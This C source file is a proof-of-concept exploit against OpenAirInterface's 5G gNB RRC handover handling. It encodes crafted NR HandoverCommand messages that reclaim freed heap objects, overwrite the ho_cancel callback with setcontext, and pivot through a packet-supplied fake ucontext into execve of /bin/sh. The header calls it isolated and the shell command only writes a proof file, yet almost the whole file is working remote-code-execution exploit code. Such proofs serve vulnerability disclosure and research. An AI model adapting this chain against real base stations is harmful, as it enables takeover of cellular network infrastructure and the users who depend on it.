/*
 * Real-codec proof for the final control-flow stage.
 *
 * Preconditions supplied by oai_handover_queued_message_overlap.c and
 * oai_rrc_callback_reclaim.c:
 *
 *   1. The RRC thread can be made to free a known live heap pointer.
 *   2. A stale nr_ho_source_cu_t callback can be overwritten by an
 *      80-byte secondaryCellGroup decoded from a network HandoverCommand.
 *
 * This proof models two such stale objects:
 *
 *   - gNB_RRC_INST: 720 bytes, reclaimed by the outer
 *     handoverCommandMessage OCTET STRING;
 *   - nr_ho_source_cu_t: 80 bytes, reclaimed by an inner
 *     secondaryCellGroup OCTET STRING.
 *
 * The outer bytes form a fake ucontext and the inner 80-byte value changes
 * ho_cancel to setcontext.  The intentionally truncated inner
 * RRCReconfiguration makes OAI take its failure callback after both decoder
 * objects have been freed.  setcontext then restores RDI/RSI/RDX/RSP/RIP
 * from the network-controlled former gNB_RRC_INST and invokes
 * execve("/bin/sh", {"sh", "-c", command, NULL}, NULL).
 *
 * This is an isolated allocator/codec proof.  It does not start nr-softmodem
 * or send SCTP packets.
 */

#define _GNU_SOURCE
#include <assert.h>
#include <errno.h>
#include <signal.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ucontext.h>
#include <unistd.h>

#include "NR_HandoverCommand.h"
#include "NR_HandoverCommand-IEs.h"
#include "NR_RRCReconfiguration.h"
#include "NR_RRCReconfiguration-IEs.h"
#include "asn_application.h"
#include "per_decoder.h"
#include "per_encoder.h"

enum {
  RRC_SIZE = 720,
  SOURCE_SIZE = 80,
  INNER_TRUNCATED_SIZE = 719,
  INNER_LATE_SIZE = 1000,
};

typedef void (*ho_cancel_t)(void *rrc, void *ue);

typedef struct source_layout {
  uint8_t prefix[32];
  ho_cancel_t ho_cancel;
  uint8_t suffix[40];
} source_layout_t;

_Static_assert(sizeof(source_layout_t) == SOURCE_SIZE,
               "unexpected source size");
_Static_assert(offsetof(source_layout_t, ho_cancel) == 32,
               "unexpected callback offset");

static size_t encode_inner(uint8_t *out, size_t out_size,
                           const uint8_t secondary[SOURCE_SIZE],
                           const uint8_t late[INNER_LATE_SIZE])
{
  NR_RRCReconfiguration_t reconfiguration = {0};
  NR_RRCReconfiguration_IEs_t ies = {0};
  OCTET_STRING_t secondary_os = {
      .buf = (uint8_t *)secondary,
      .size = SOURCE_SIZE,
  };
  OCTET_STRING_t late_os = {
      .buf = (uint8_t *)late,
      .size = INNER_LATE_SIZE,
  };

  reconfiguration.rrc_TransactionIdentifier = 0;
  reconfiguration.criticalExtensions.present =
      NR_RRCReconfiguration__criticalExtensions_PR_rrcReconfiguration;
  reconfiguration.criticalExtensions.choice.rrcReconfiguration = &ies;
  ies.secondaryCellGroup = &secondary_os;
  ies.lateNonCriticalExtension = &late_os;

  asn_enc_rval_t er =
      uper_encode_to_buffer(&asn_DEF_NR_RRCReconfiguration, NULL,
                            &reconfiguration, out, out_size);
  assert(er.encoded > 0);
  return (size_t)((er.encoded + 7) / 8);
}

static size_t encode_outer(uint8_t *out, size_t out_size,
                           const uint8_t *inner, size_t inner_size)
{
  NR_HandoverCommand_t command = {0};
  struct NR_HandoverCommand__criticalExtensions__c1 c1 = {0};
  NR_HandoverCommand_IEs_t ies = {0};

  command.criticalExtensions.present =
      NR_HandoverCommand__criticalExtensions_PR_c1;
  command.criticalExtensions.choice.c1 = &c1;
  c1.present =
      NR_HandoverCommand__criticalExtensions__c1_PR_handoverCommand;
  c1.choice.handoverCommand = &ies;
  ies.handoverCommandMessage.buf = (uint8_t *)inner;
  ies.handoverCommandMessage.size = inner_size;

  asn_enc_rval_t er =
      uper_encode_to_buffer(&asn_DEF_NR_HandoverCommand, NULL, &command,
                            out, out_size);
  assert(er.encoded > 0);
  return (size_t)((er.encoded + 7) / 8);
}

static void patch_u64(uint8_t *encoded, const uint8_t *zero_encoding,
                      const uint8_t *ff_encoding, size_t offset,
                      uint64_t value)
{
  for (size_t i = 0; i < sizeof(value); ++i) {
    /*
     * This verifies that the byte lies wholly inside the unconstrained late
     * OCTET STRING rather than in PER structure/length bits.
     */
    assert((uint8_t)(zero_encoding[offset + i]
                     ^ ff_encoding[offset + i]) == 0xff);
  }
  memcpy(encoded + offset, &value, sizeof(value));
}

__attribute__((noinline))
static ho_cancel_t load_callback(uintptr_t source_address)
{
  ho_cancel_t callback = NULL;
  memcpy(&callback, (const void *)(source_address + 32), sizeof(callback));
  return callback;
}

__attribute__((noinline))
static void invoke_callback(ho_cancel_t callback, uintptr_t first_argument)
{
  callback((void *)first_argument, NULL);
}

__attribute__((noinline))
static void release_object(void *object)
{
  free(object);
}

static ho_cancel_t callback_for_free(void)
{
  void (*free_function)(void *) = free;
  ho_cancel_t callback;
  _Static_assert(sizeof(callback) == sizeof(free_function),
                 "function pointer sizes differ");
  memcpy(&callback, &free_function, sizeof(callback));
  return callback;
}

static ho_cancel_t callback_for_setcontext(void)
{
  int (*setcontext_function)(const ucontext_t *) = setcontext;
  ho_cancel_t callback;
  _Static_assert(sizeof(callback) == sizeof(setcontext_function),
                 "function pointer sizes differ");
  memcpy(&callback, &setcontext_function, sizeof(callback));
  return callback;
}

static uint8_t signal_stack[65536];

static void crash_handler(int signal_number, siginfo_t *info, void *context)
{
  ucontext_t *uc = context;
  dprintf(STDERR_FILENO,
          "signal %d addr=%p rip=%#llx rsp=%#llx rdi=%#llx\n",
          signal_number,
          info->si_addr,
          (unsigned long long)uc->uc_mcontext.gregs[REG_RIP],
          (unsigned long long)uc->uc_mcontext.gregs[REG_RSP],
          (unsigned long long)uc->uc_mcontext.gregs[REG_RDI]);
  _exit(128 + signal_number);
}

int main(void)
{
  static const char filename[] = "/bin/sh";
  static const char arg0[] = "sh";
  static const char arg1[] = "-c";
  static const char command[] =
      "printf packet-controlled > /tmp/oai_setcontext_rce_proof";

  uint8_t secondary[SOURCE_SIZE] = {0};
  uint8_t late_zero[INNER_LATE_SIZE] = {0};
  uint8_t late_ff[INNER_LATE_SIZE];
  uint8_t inner[2048] = {0};
  uint8_t inner_zero[2048] = {0};
  uint8_t inner_ff[2048] = {0};
  uint8_t packet[2048] = {0};
  uint8_t free_payload[SOURCE_SIZE] = {0};
  uint8_t free_packet[256] = {0};

  stack_t ss = {
      .ss_sp = signal_stack,
      .ss_size = sizeof(signal_stack),
  };
  assert(sigaltstack(&ss, NULL) == 0);
  struct sigaction sa = {
      .sa_sigaction = crash_handler,
      .sa_flags = SA_SIGINFO | SA_ONSTACK,
  };
  sigemptyset(&sa.sa_mask);
  assert(sigaction(SIGSEGV, &sa, NULL) == 0);
  assert(sigaction(SIGBUS, &sa, NULL) == 0);

  memset(late_ff, 0xff, sizeof(late_ff));

  ho_cancel_t free_callback = callback_for_free();
  memcpy(free_payload + 32, &free_callback, sizeof(free_callback));
  size_t free_packet_size =
      encode_outer(free_packet, sizeof(free_packet),
                   free_payload, sizeof(free_payload));

  ho_cancel_t setcontext_callback = callback_for_setcontext();
  memcpy(secondary + 32, &setcontext_callback,
         sizeof(setcontext_callback));

  size_t inner_size =
      encode_inner(inner, sizeof(inner), secondary, late_zero);
  size_t zero_size =
      encode_inner(inner_zero, sizeof(inner_zero), secondary, late_zero);
  size_t ff_size =
      encode_inner(inner_ff, sizeof(inner_ff), secondary, late_ff);
  assert(inner_size == zero_size);
  assert(inner_size == ff_size);
  assert(inner_size > INNER_TRUNCATED_SIZE);

  /*
   * These are the offsets consumed by glibc setcontext on x86-64:
   *   0x68 RDI, 0x70 RSI, 0x88 RDX, 0xa0 RSP, 0xa8 RIP,
   *   0xe0 fpstate pointer,
   *   0x128 signal mask, 0x1c0 MXCSR.
   * The fake stack, argv vector, and strings also live inside the 720-byte
   * object.
   */
  uint8_t *rrc = calloc(1, RRC_SIZE);
  source_layout_t *source = calloc(1, sizeof(*source));
  assert(rrc && source);
  uintptr_t rrc_address = (uintptr_t)rrc;
  uintptr_t source_address = (uintptr_t)source;

  const size_t fake_stack_offset = 0x238;
  const size_t fpstate_offset = 0x200;
  const size_t argv_offset = 0x250;
  const size_t filename_offset = 0x278;
  const size_t arg0_offset = 0x280;
  const size_t arg1_offset = 0x288;
  const size_t command_offset = 0x290;
  assert(command_offset + sizeof(command) < RRC_SIZE);

  patch_u64(inner, inner_zero, inner_ff, 0x68,
            rrc_address + filename_offset);
  patch_u64(inner, inner_zero, inner_ff, 0x70,
            rrc_address + argv_offset);
  patch_u64(inner, inner_zero, inner_ff, 0x88, 0);
  patch_u64(inner, inner_zero, inner_ff, 0xa0,
            rrc_address + fake_stack_offset);
  patch_u64(inner, inner_zero, inner_ff, 0xa8,
            (uintptr_t)execve);
  patch_u64(inner, inner_zero, inner_ff, 0xe0,
            rrc_address + fpstate_offset);
  patch_u64(inner, inner_zero, inner_ff, fake_stack_offset,
            (uintptr_t)_exit);

  uint64_t argv[] = {
      rrc_address + arg0_offset,
      rrc_address + arg1_offset,
      rrc_address + command_offset,
      0,
  };
  for (size_t i = 0; i < sizeof(argv); ++i)
    assert((uint8_t)(inner_zero[argv_offset + i]
                     ^ inner_ff[argv_offset + i]) == 0xff);
  memcpy(inner + argv_offset, argv, sizeof(argv));

  for (size_t i = 0; i < sizeof(filename); ++i)
    assert((uint8_t)(inner_zero[filename_offset + i]
                     ^ inner_ff[filename_offset + i]) == 0xff);
  memcpy(inner + filename_offset, filename, sizeof(filename));
  memcpy(inner + arg0_offset, arg0, sizeof(arg0));
  memcpy(inner + arg1_offset, arg1, sizeof(arg1));
  memcpy(inner + command_offset, command, sizeof(command));

  /*
   * A zero signal mask and MXCSR value are valid.  Keep these ranges inside
   * lateNonCriticalExtension data while preserving the fake pointers above.
   */
  memset(inner + 0x128, 0, 8);
  memset(inner + 0x1c0, 0, 4);
  memset(inner + fpstate_offset, 0, 32);

  size_t packet_size =
      encode_outer(packet, sizeof(packet), inner,
                   INNER_TRUNCATED_SIZE);
  printf("inner RRCReconfiguration: %zu bytes, truncated to %d\n",
         inner_size, INNER_TRUNCATED_SIZE);
  printf("outer NR HandoverCommand: %zu bytes\n", packet_size);
  printf("stale rrc=%p source=%p\n", (void *)rrc, (void *)source);

  /*
   * First use the queued-message arbitrary-free primitive on the live source
   * object.  A network HandoverCommand then reclaims it and installs
   * ho_cancel=free.  A following malformed command reaches that callback with
   * RDI=rrc and therefore frees the live 720-byte gNB_RRC_INST.
   *
   * The real pre-decode UE lookup uses its tree root at rrc+0xd0, outside the
   * 16 bytes overwritten by tcache metadata after free(rrc).
   */
  release_object(source);

  NR_HandoverCommand_t *free_outer = NULL;
  asn_dec_rval_t free_dr =
      uper_decode_complete(NULL, &asn_DEF_NR_HandoverCommand,
                           (void **)&free_outer,
                           free_packet, free_packet_size);
  assert(free_dr.code == RC_OK);
  OCTET_STRING_t *free_message =
      &free_outer->criticalExtensions.choice.c1->choice.handoverCommand
           ->handoverCommandMessage;
  assert((uintptr_t)free_message->buf == source_address);
  ASN_STRUCT_FREE(asn_DEF_NR_HandoverCommand, free_outer);

  ho_cancel_t first_overwrite = load_callback(source_address);
  printf("first callback=%p free=%p; freeing live RRC through callback\n",
         (void *)first_overwrite, (void *)free_callback);
  assert(first_overwrite == free_callback);
  invoke_callback(first_overwrite, rrc_address);

  NR_HandoverCommand_t *outer = NULL;
  asn_dec_rval_t outer_dr =
      uper_decode_complete(NULL, &asn_DEF_NR_HandoverCommand,
                           (void **)&outer, packet, packet_size);
  assert(outer_dr.code == RC_OK);
  OCTET_STRING_t *outer_message =
      &outer->criticalExtensions.choice.c1->choice.handoverCommand
           ->handoverCommandMessage;
  printf("outer OCTET buffer=%p reclaimed rrc=%s\n",
         (void *)outer_message->buf,
         (uintptr_t)outer_message->buf == rrc_address ? "yes" : "no");
  assert((uintptr_t)outer_message->buf == rrc_address);

  NR_RRCReconfiguration_t *decoded_inner =
      calloc(1, sizeof(*decoded_inner));
  assert(decoded_inner);
  asn_dec_rval_t inner_dr =
      uper_decode_complete(NULL, &asn_DEF_NR_RRCReconfiguration,
                           (void **)&decoded_inner, outer_message->buf,
                           outer_message->size);
  printf("truncated inner decode result=%d\n", inner_dr.code);
  assert(inner_dr.code != RC_OK);
  assert(decoded_inner->criticalExtensions.choice.rrcReconfiguration);
  OCTET_STRING_t *decoded_secondary =
      decoded_inner->criticalExtensions.choice.rrcReconfiguration
          ->secondaryCellGroup;
  assert(decoded_secondary);
  printf("secondaryCellGroup buffer=%p reclaimed source=%s\n",
         (void *)decoded_secondary->buf,
         (uintptr_t)decoded_secondary->buf == source_address ? "yes" : "no");
  assert((uintptr_t)decoded_secondary->buf == source_address);

  ASN_STRUCT_FREE(asn_DEF_NR_RRCReconfiguration, decoded_inner);
  ASN_STRUCT_FREE(asn_DEF_NR_HandoverCommand, outer);

  ho_cancel_t overwritten = load_callback(source_address);
  printf("surviving callback=%p setcontext=%p\n",
         (void *)overwritten, (void *)setcontext_callback);
  assert(overwritten == setcontext_callback);
  uint64_t context_rdi;
  uint64_t context_rsp;
  uint64_t context_rip;
  uint64_t context_fpstate;
  memcpy(&context_rdi, (void *)(rrc_address + 0x68), 8);
  memcpy(&context_rsp, (void *)(rrc_address + 0xa0), 8);
  memcpy(&context_rip, (void *)(rrc_address + 0xa8), 8);
  memcpy(&context_fpstate, (void *)(rrc_address + 0xe0), 8);
  printf("fake context: rdi=%p rsp=%p rip=%p fpstate=%p\n",
         (void *)(uintptr_t)context_rdi,
         (void *)(uintptr_t)context_rsp,
         (void *)(uintptr_t)context_rip,
         (void *)(uintptr_t)context_fpstate);
  puts("transferring control through packet-supplied fake ucontext");
  fflush(stdout);

  /*
   * Does not return: setcontext loads RDI/RSP/RIP from the reclaimed RRC
   * object.  execve() replaces the proof process with /bin/sh, which writes
   * the proof file.
   */
  invoke_callback(overwritten, rrc_address);
  fprintf(stderr, "setcontext unexpectedly returned: errno=%d\n", errno);
  return 1;
}
